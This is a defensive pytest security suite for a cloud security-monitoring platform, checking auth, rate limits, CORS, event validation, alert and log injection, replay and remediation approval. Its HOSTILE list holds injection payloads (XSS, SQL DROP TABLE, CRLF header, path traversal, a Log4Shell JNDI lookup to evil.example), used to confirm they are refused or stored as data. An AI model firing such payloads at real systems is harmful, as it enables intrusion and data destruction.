"""Security tests (brief section 41) for the threat model in docs/threat-model.md.

Each test names the threat (T1-T10) it covers. No offensive tooling: the tests send the
requests and payloads an attacker could send and check that the platform refuses them or
handles them safely. Related checks elsewhere: tests/unit/test_api.py (401/403 per role),
test_analyzer_api.py (malformed push, duplicates), test_remediation.py (policy, approver,
re-checks), test_ingestion_api.py (invalid CloudEvents), frontend/lib/proxy-guard.test.ts
(CSRF on the dashboard proxy).
"""

import base64
import io
import json
import logging

import pytest
from fastapi import HTTPException
from fastapi.testclient import TestClient

import api.auth as auth
from alerting.providers import AlertItem, AlertMessage, EmailProvider, SlackProvider
from analyzer.dedup import InMemoryProcessedEventStore
from analyzer.main import app as analyzer_app
from analyzer.main import get_processor
from analyzer.processor import EventProcessor
from analyzer.sinks import InMemoryEventSink
from api.main import app as api_app
from api.ratelimit import RateLimiter
from common.config import get_settings
from common.logging import JsonFormatter
from models.enums import EventSource
from remediation.models import RemediationStatus as R
from synthetic.scenarios import generate
from tests.unit.test_remediation import ADMIN, BUCKET, approve, proposed, public_event

HOSTILE = [
    "<script>alert(1)</script>",
    "<https://evil.example|Open in dashboard>",
    "<!channel> urgent",
    "x\r\nSubject: injected",
    "../../etc/passwd",
    "'; DROP TABLE findings; --",
    "${jndi:ldap://evil.example/a}",
    "‮exe.txt",
]


# --- fixtures ----------------------------------------------------------------------------------


@pytest.fixture
def iap(monkeypatch):
    """API in IAP mode; signature check stubbed (token text = e-mail, 'bad' = invalid)."""
    monkeypatch.setenv("AUTH_MODE", "iap")
    get_settings.cache_clear()
    auth.read_limiter.cache_clear()
    auth.write_limiter.cache_clear()

    def fake_verify(token, audience):
        if token == "bad":
            raise HTTPException(status_code=401, detail="invalid identity token")
        return token

    monkeypatch.setattr(auth, "verify_iap_jwt", fake_verify)
    monkeypatch.setattr(
        auth, "load_access", lambda _: {"admin@x.test": "admin", "viewer@x.test": "viewer"}
    )
    yield TestClient(api_app)
    get_settings.cache_clear()
    auth.read_limiter.cache_clear()
    auth.write_limiter.cache_clear()


def as_user(email):
    return {"x-goog-iap-jwt-assertion": email}


def push(data: bytes, message_id="m-1"):
    return {
        "message": {"data": base64.b64encode(data).decode(), "messageId": message_id},
        "subscription": "projects/p/subscriptions/security-events-analyzer",
    }


@pytest.fixture
def analyzer():
    sink = InMemoryEventSink()
    processor = EventProcessor(InMemoryProcessedEventStore(), [sink])
    analyzer_app.dependency_overrides[get_processor] = lambda: processor
    yield TestClient(analyzer_app), sink
    analyzer_app.dependency_overrides.clear()


# --- T2 unauthorized dashboard / API access ----------------------------------------------------

STATE_CHANGES = [
    ("/api/findings/f-1/status", {"status": "ACKNOWLEDGED"}),
    ("/api/remediations/rem-" + "a" * 24 + "/approve", {}),
    ("/api/remediations/rem-" + "a" * 24 + "/reject", {}),
]


@pytest.mark.parametrize(("path", "body"), STATE_CHANGES)
@pytest.mark.parametrize(
    ("headers", "code"),
    [({}, 401), (as_user("bad"), 401), (as_user("stranger@x.test"), 403),
     (as_user("viewer@x.test"), 403)],
)
def test_state_changes_need_an_authenticated_admin(iap, path, body, headers, code):
    """T2/T5: no token, a forged token, an unlisted user and a viewer cannot change state."""
    assert iap.post(path, json=body, headers=headers).status_code == code


def test_identity_headers_other_than_the_verified_jwt_are_ignored(iap):
    """T2: IAP's unsigned convenience headers must not be trusted (only the signed JWT)."""
    spoofed = {
        "x-goog-authenticated-user-email": "accounts.google.com:admin@x.test",
        "x-forwarded-user": "admin@x.test",
        "x-goog-iap-jwt-assertion": "viewer@x.test",
    }
    assert iap.get("/api/me", headers=spoofed).json()["email"] == "viewer@x.test"
    r = iap.post("/api/findings/f-1/status", json={"status": "ACKNOWLEDGED"}, headers=spoofed)
    assert r.status_code == 403


def test_access_list_lookup_is_case_insensitive_but_exact():
    """T2: role mapping cannot be widened by case tricks or look-alike addresses."""
    roles = {"admin@x.test": "admin"}
    assert auth.role_for("ADMIN@X.TEST", roles).is_admin
    for email in ["admin@x.test.evil.example", "admin@x.test ", "evil+admin@x.test", ""]:
        with pytest.raises(HTTPException) as exc:
            auth.role_for(email, roles)
        assert exc.value.status_code == 403


def test_local_auth_mode_cannot_run_on_cloud_run(monkeypatch):
    """T5: the developer shortcut (no login) refuses to work in a deployment."""
    monkeypatch.setenv("AUTH_MODE", "local")
    monkeypatch.setenv("K_SERVICE", "secmon-api")
    get_settings.cache_clear()
    try:
        assert TestClient(api_app).get("/api/findings").status_code == 500
    finally:
        get_settings.cache_clear()


# --- T3 credential compromise: rate limits ------------------------------------------------------


def test_read_rate_limit_per_user(iap, monkeypatch):
    """T3: one session cannot run unbounded BigQuery-backed reads."""
    monkeypatch.setenv("API_RATE_LIMIT_PER_MINUTE", "3")
    get_settings.cache_clear()
    codes = [iap.get("/api/me", headers=as_user("viewer@x.test")).status_code for _ in range(4)]
    assert codes == [200, 200, 200, 429]
    r = iap.get("/api/me", headers=as_user("viewer@x.test"))
    assert r.status_code == 429 and 1 <= int(r.headers["retry-after"]) <= 60
    # another user has their own budget
    assert iap.get("/api/me", headers=as_user("admin@x.test")).status_code == 200


def test_write_rate_limit_is_separate_and_smaller(iap, monkeypatch):
    """T3: state changes have their own budget, checked after the admin check."""
    monkeypatch.setenv("API_WRITE_RATE_LIMIT_PER_MINUTE", "2")
    get_settings.cache_clear()
    path = "/api/remediations/rem-" + "a" * 24 + "/reject"
    codes = [iap.post(path, headers=as_user("admin@x.test")).status_code for _ in range(3)]
    assert codes == [404, 404, 429]  # unknown record, then refused by the limiter
    assert iap.get("/api/me", headers=as_user("admin@x.test")).status_code == 200


def test_rate_limiter_window_resets():
    now = [0.0]
    limiter = RateLimiter(2, 60, clock=lambda: now[0])
    limiter.check("u")
    limiter.check("u")
    with pytest.raises(HTTPException):
        limiter.check("u")
    now[0] = 60.0
    limiter.check("u")
    RateLimiter(0).check("u")  # 0 switches the limit off


def test_api_security_headers(iap):
    r = iap.get("/api/me", headers=as_user("viewer@x.test"))
    assert r.headers["content-security-policy"].startswith("default-src 'none'")
    assert r.headers["x-frame-options"] == "DENY"
    assert r.headers["x-content-type-options"] == "nosniff"
    assert r.headers["cache-control"] == "no-store"
    assert "max-age=" in r.headers["strict-transport-security"]


def test_cors_does_not_allow_foreign_origins_or_credentials(iap):
    r = iap.options(
        "/api/findings",
        headers={"Origin": "https://evil.example", "Access-Control-Request-Method": "POST"},
    )
    assert r.headers.get("access-control-allow-origin") != "https://evil.example"
    assert r.headers.get("access-control-allow-credentials") is None


# --- T4 malicious event content / invalid payloads ---------------------------------------------


@pytest.mark.parametrize(
    "data",
    [
        b"not json",
        b"[]",
        b'{"event_id": 1}',
        json.dumps({"event_id": "e", "source": "NOT_A_SOURCE"}).encode(),
        b"{" * 5000,  # deeply nested / truncated JSON
    ],
)
def test_invalid_event_payloads_are_rejected_not_processed(analyzer, data):
    """T4: anything that is not a valid NormalizedSecurityEvent is refused (400 -> DLQ)."""
    client, sink = analyzer
    assert client.post("/", json=push(data)).status_code == 400
    assert sink.rows == []


@pytest.mark.parametrize("value", HOSTILE)
def test_hostile_field_content_is_stored_as_data(analyzer, value):
    """T4: hostile strings in principal/resource are processed as plain data, not code."""
    client, sink = analyzer
    event = generate("owner_grant").model_copy(
        update={"principal_email": value, "resource_name": f"projects/p/{value}"}
    )
    r = client.post("/", json=push(event.model_dump_json().encode()))
    assert r.status_code == 200 and r.headers["content-type"] == "application/json"
    assert sink.rows[0]["principal_email"] == value  # unchanged, no evaluation


@pytest.mark.parametrize("value", HOSTILE)
def test_hostile_content_cannot_inject_into_alerts(value):
    """T8: alert manipulation through event fields (Slack mrkdwn links/mentions, mail headers)."""
    item = AlertItem(
        finding_id="f-1", rule_id="IAM-001", title="Owner role granted", severity="HIGH",
        risk_score=70.0, baseline_score=65.0, principal=value, resource=value,
        environment=None, contributors=[value], recommended_action="Remove the binding.",
        url="https://dashboard.example/findings/f-1", change="created", synthetic=False,
    )
    message = AlertMessage("e-1", "SetIamPolicy", value, [item])
    text = SlackProvider("https://hooks.slack.com/services/T/B/x").payload(message)
    section = text["blocks"][1]["text"]["text"]
    assert "<https://evil" not in section and "<!channel>" not in section
    assert section.count("<") == 1  # only our own dashboard link
    mail = EmailProvider("smtp.example", 587, "", "", "from@x.test", ["to@x.test"]).build(message)
    assert mail["Subject"] == "[SecMon HIGH] Owner role granted"  # subject never uses event data
    assert "injected" not in "".join(f"{k}: {v}" for k, v in mail.items() if k != "Subject")


def test_hostile_content_cannot_forge_log_lines():
    """T4/T8: CR/LF in a field cannot start a new (forged) structured log entry."""
    stream = io.StringIO()
    handler = logging.StreamHandler(stream)
    handler.setFormatter(JsonFormatter("analyzer"))
    log = logging.getLogger("security-test")
    log.addHandler(handler)
    try:
        log.warning("event rejected", extra={"reason": 'x\n{"severity": "INFO", "message": "ok"}'})
    finally:
        log.removeHandler(handler)
    lines = stream.getvalue().strip().splitlines()
    assert len(lines) == 1 and json.loads(lines[0])["severity"] == "WARNING"


# --- T9 replayed / duplicate events --------------------------------------------------------------


def test_replayed_event_with_changed_content_is_not_reprocessed(analyzer):
    """T9: a replay keeps its event_id; a tampered copy cannot overwrite the first result."""
    client, sink = analyzer
    event = generate("owner_grant")
    assert client.post("/", json=push(event.model_dump_json().encode(), "m-1")).json()[
        "status"] == "processed"
    tampered = event.model_copy(update={"principal_email": "someone-else@example.test"})
    r = client.post("/", json=push(tampered.model_dump_json().encode(), "m-2"))
    assert r.status_code == 200 and r.json()["status"] == "duplicate"
    assert len(sink.rows) == 1 and sink.rows[0]["principal_email"] == event.principal_email


# --- T1 event spoofing / T5 unauthorized remediation ---------------------------------------------


def test_spoofed_public_bucket_event_changes_nothing(env):
    """T1/T5: a fake 'bucket made public' event for a private bucket ends in NOT_NEEDED.

    The remediation dry run reads the live bucket policy; the event's claim is never used
    as the description of what to change.
    """
    env["buckets"].buckets[BUCKET].bindings = [
        {"role": "roles/storage.admin", "members": ["user:owner@example.test"]}
    ]
    before = json.dumps(env["buckets"].buckets[BUCKET].bindings)
    rid = proposed(env)
    assert env["engine"]().handle(rid) == R.NOT_NEEDED.value
    approve(env, rid)
    env["engine"](can_execute=True).handle(rid)
    assert json.dumps(env["buckets"].buckets[BUCKET].bindings) == before


def test_spoofed_event_for_a_non_allowlisted_bucket_proposes_nothing(env):
    """T5/T6: events about other buckets never reach the remediation engine."""
    env["processor"].process(public_event(bucket="production-data", event_id="e-prod"))
    assert env["dispatcher"].sent == []


def test_spoofed_synthetic_flag_cannot_be_used_to_remediate(env):
    env["processor"].process(public_event(event_id="e-syn", source=EventSource.SYNTHETIC))
    assert env["dispatcher"].sent == []


def test_remediation_request_cannot_choose_the_action(env):
    """T5 (brief section 43): the request carries only an ID; extra fields are ignored."""
    from remediation.main import app, get_engine

    rid = proposed(env)
    app.dependency_overrides[get_engine] = lambda: env["engine"](can_execute=True)
    try:
        client = TestClient(app)
        crafted = {
            "remediation_id": rid,
            "action": "delete_bucket",
            "resource": "projects/_/buckets/production-data",
            "approved_by": ADMIN,
            "status": "APPROVED",
        }
        body = {"message": {"data": base64.b64encode(json.dumps(crafted).encode()).decode(),
                            "messageId": "1"}, "subscription": "s"}
        r = client.post("/", json=body)
    finally:
        app.dependency_overrides.clear()
    # dry run only: the message could not approve it or pick another resource/action
    assert r.status_code == 200 and r.json()["status"] == R.AWAITING_APPROVAL.value
    record = env["records"].get(rid)
    assert record.approved_by is None and BUCKET in json.dumps(record.target)
    assert "production-data" not in json.dumps(record.model_dump(mode="json"))


@pytest.mark.parametrize(
    ("approver", "can_execute"), [("viewer@x.test", True), (None, True), (ADMIN, False)]
)
def test_execution_needs_admin_approval_and_enabled_flags(env, approver, can_execute):
    """T5: approval by a non-admin or nobody, or execution while switched off, is BLOCKED."""
    before = json.dumps(env["buckets"].buckets[BUCKET].bindings)
    rid = proposed(env)
    env["engine"]().handle(rid)
    approve(env, rid, by=approver)
    assert env["engine"](can_execute=can_execute).handle(rid) == R.BLOCKED.value
    assert json.dumps(env["buckets"].buckets[BUCKET].bindings) == before


def test_default_settings_never_execute():
    """T5/T6: the shipped defaults are REMEDIATION_ENABLED=false and DRY_RUN=true."""
    from common.config import Settings

    s = Settings()
    assert s.remediation_enabled is False and s.dry_run is True
    assert s.remediation_can_execute is False
